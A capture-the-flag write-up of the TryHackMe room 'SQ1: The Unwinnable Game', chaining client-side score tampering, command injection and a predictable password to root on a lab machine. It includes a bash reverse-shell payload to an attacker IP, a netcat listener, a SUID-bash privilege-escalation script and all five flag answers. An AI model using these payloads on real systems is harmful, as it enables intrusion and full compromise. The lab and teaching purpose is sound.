# SQ1: The Unwinnable Game — TryHackMe Side Quest 1

**Platform:** [TryHackMe](https://tryhackme.com/)  
**Event:** Advent of Cyber 2026 — Side Quest 1  
**Room:** [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)  
**Difficulty:** As listed on TryHackMe  
**Target IP:** `10.48.148.215`  
**Machine:** `aoc2026_sidequest_1_v2`  
**Completion:** 100% (5/5 Flags)  
**Category:** Web Security, Command Injection, Linux Privilege Escalation

---

## Overview

SQ1: The Unwinnable Game is a multi-stage security challenge that demonstrates how weaknesses in web application logic can lead to full system compromise.

The investigation begins with a game interface that trusts client-side score validation. By manipulating the score submission process, the vault becomes accessible. Further investigation reveals a command injection vulnerability in the recovery workflow, allowing initial access to the target machine.

After obtaining a shell, the investigation moves through exposed application files, predictable credential generation, and an insecure root-level maintenance process. These weaknesses ultimately provide a path to root access.

This challenge demonstrates how multiple seemingly separate security weaknesses can be chained together to compromise an entire system.

## Learning Objectives

- Identify insecure client-side validation.
- Understand how command injection vulnerabilities occur.
- Establish and interact with a reverse shell.
- Perform Linux enumeration after initial access.
- Identify predictable credential-generation mechanisms.
- Analyze insecure privileged scripts and scheduled processes.
- Understand Linux SUID-based privilege escalation.
- Recommend security controls to prevent similar vulnerabilities.

---

## Technical Walkthrough

### Flag 1: Claim the Prize the Game Always Promised

**Flag:**

`THM{never_trust_a_client_side_scoreboard}`

**Objective:** Bypass the game's score validation.

**Investigation:**

1. Open the game interface on port `31337`:

   `http://10.48.148.215:31337/`

2. Inspect the client-side JavaScript to understand how scores are submitted and how the game evaluates winning conditions.
3. Identify that the score validation relies on client-side logic rather than being securely enforced by the server.
4. Open the browser Developer Tools Console and submit a score directly:

   ```javascript
   submitScore(999);
   ```

5. The manipulated score satisfies the winning condition and unlocks the `/vault` route.

**Security Insight:** Client-side validation must never be treated as a security boundary. All important authorization decisions and score validation should be enforced server-side.

---

### Flag 2: Your First Foothold on the Machine

**Flag:**

`THM{the_stream_gives_up_its_files}`

**Objective:** Exploit command injection to obtain initial access.

**Investigation:**

1. Navigate to the unlocked vault:

   `http://10.48.148.215:31337/vault`

2. Investigate the recovery functionality and identify how the `household` input is passed to `/opt/cypher-stream/recover.sh`.
3. The application passes user-controlled input into a shell without proper sanitization or argument separation, creating a command injection vulnerability.
4. Start a Netcat listener on the AttackBox:

   ```bash
   nc -lvnp 4445
   ```

5. Submit the following payload through the `household` field:

   ```bash
   creekside_inn; bash -c 'bash -i >& /dev/tcp/10.48.187.95/4445 0>&1'
   ```

6. When the reverse shell connects, verify the current user:

   ```bash
   whoami
   ```

7. Read the user flag:

   ```bash
   cat /home/relay/user.txt
   ```

**Security Insight:** Passing untrusted input into shell commands can allow attackers to execute arbitrary commands. Applications should avoid shell invocation and use safe process execution with separate arguments and strict input validation.

---

### Flag 3: The Relay Left Notes to Itself

**Flag:**

`THM{the_key_was_hiding_in_the_comments}`

**Objective:** Enumerate the compromised account and discover exposed information.

**Investigation:**

After obtaining access as `relay`, inspect the user's home directory, command history, and application files.

1. Review command history:

   ```bash
   cat ~/.bash_history
   ```

2. Enumerate relevant directories:

   ```bash
   ls -la ~ ~/relay-app /opt/cypher-stream/
   ```

3. Inspect the application notes and key-generation script:

   ```bash
   cat /opt/cypher-stream/flag_enum.txt
   cat /opt/cypher-stream/keygen.py
   ```

4. Analyze comments and exposed information to identify the next stage of the challenge.

**Security Insight:** Sensitive information should not be stored in exposed application directories, source-code comments, or accessible notes. File permissions and secret-management practices are essential for protecting credentials and operational information.

---

### Flag 4: The Same Recipe, Every Time

**Flag:**

`THM{same_recipe_every_time}`

**Objective:** Discover and exploit predictable password generation.

**Investigation:**

1. Examine the credential-generation logic:

   ```bash
   cat /opt/cypher-stream/keygen.py
   ```

2. Identify how the script generates credentials using predictable host information, including `socket.gethostname()`, combined with a static salt called `ROTATION_SALT`.
3. The script uses SHA-256 hashing and extracts a 16-character portion of the resulting hash.
4. Execute the generator:

   ```bash
   python3 /opt/cypher-stream/keygen.py
   ```

5. Use the generated password to switch to the `operator` account:

   ```bash
   su operator
   ```

6. Inspect the account's files:

   ```bash
   ls -la ~ /home/operator
   ```

7. Locate the flag in the relevant account files.

**Security Insight:** Passwords should not be generated using predictable host attributes and static salts. Use cryptographically secure random secrets, unique credentials, and appropriate password-hashing mechanisms.

---

### Flag 5: Who Really Runs the Relay?

**Flag:**

`THM{the_yeti_trusted_too_soon}`

**Objective:** Identify and exploit an insecure privileged maintenance process.

**Investigation:**

1. Inspect the operator's documentation and maintenance directory:

   ```bash
   cat /home/operator/README
   ls -la /home/operator/maintenance/
   ```

2. Examine the maintenance runner:

   ```bash
   cat /opt/cypher-stream/relay-maintenance-runner.py
   ```

3. Identify that the root-owned maintenance process monitors `/home/operator/maintenance/` and executes scripts owned by the `operator` account using `/bin/bash`.
4. Since the process executes user-controlled scripts with root privileges, it creates a privilege-escalation vulnerability.
5. While logged in as `operator`, create a maintenance script:

   ```bash
   cat > /home/operator/maintenance/run.sh <<'EOF'
   #!/bin/bash
   cp /bin/bash /tmp/rootbash
   chmod +s /tmp/rootbash
   EOF
   ```

6. Make the script executable:

   ```bash
   chmod +x /home/operator/maintenance/run.sh
   ```

7. Allow the maintenance runner to execute and remove the script.
8. Execute the resulting SUID-enabled Bash binary:

   ```bash
   /tmp/rootbash -p
   ```

9. Read the root flag:

   ```bash
   cat /root/root.txt
   ```

**Security Insight:** Privileged services must never blindly execute scripts from directories writable by untrusted users. Root-level automation should validate ownership, permissions, file integrity, and execution paths while following the principle of least privilege.

---

## Flags Summary

| Flag | Objective | Result |
|---|---|---|
| 1 | Bypass client-side score validation | Captured |
| 2 | Exploit command injection | Captured |
| 3 | Enumerate exposed application information | Captured |
| 4 | Exploit predictable credential generation | Captured |
| 5 | Escalate privileges to root | Captured |

**Final Result:** 5/5 flags captured — 100% completion.

---

## Vulnerabilities Identified and Remediation

| Vulnerability | Risk | Recommended Remediation |
|---|---|---|
| Client-side state trust | Unauthorized access and score manipulation | Enforce validation and authorization server-side |
| Command injection | Arbitrary command execution | Avoid shell-based execution; use parameterized process calls and strict allowlists |
| Exposed application information | Information disclosure | Restrict file permissions and remove sensitive data from accessible files |
| Predictable password generation | Credential compromise | Use cryptographically secure random secrets and unique credentials |
| Insecure privileged runner | Root-level privilege escalation | Never execute user-writable scripts as root; validate ownership and permissions |

## Tools and Techniques Used

- **Browser Developer Tools:** Inspecting and manipulating client-side application behavior.
- **Netcat:** Establishing a reverse-shell listener.
- **Linux CLI:** Enumerating users, directories, files, and permissions.
- **Python:** Analyzing and executing credential-generation logic.
- **Bash:** Understanding shell behavior and SUID privilege escalation.
- **Manual Code Review:** Examining application scripts and privileged automation.

## Key Takeaways

1. Client-side validation is not a substitute for server-side security enforcement.
2. Unsanitized user input passed to a shell can result in command injection.
3. Linux enumeration is essential after obtaining initial access.
4. Predictable credential-generation algorithms can expose privileged accounts.
5. Root-owned automation becomes dangerous when it executes user-controlled files.
6. Privilege escalation often results from combining several weaknesses rather than exploiting one isolated vulnerability.

## Conclusion

SQ1: The Unwinnable Game demonstrated a complete attack chain, beginning with client-side manipulation and progressing through command injection, Linux enumeration, credential discovery, and privilege escalation.

The most important lesson is that security weaknesses across different application layers can combine to create a serious compromise. Secure development practices, proper access controls, strong credential management, and careful privilege separation are essential to preventing these attack paths.

**Challenge Status:** Completed  
**Flags Captured:** 5/5  
**Learning Focus:** Web Application Security, Linux Enumeration, Command Injection, Credential Security, and Privilege Escalation.
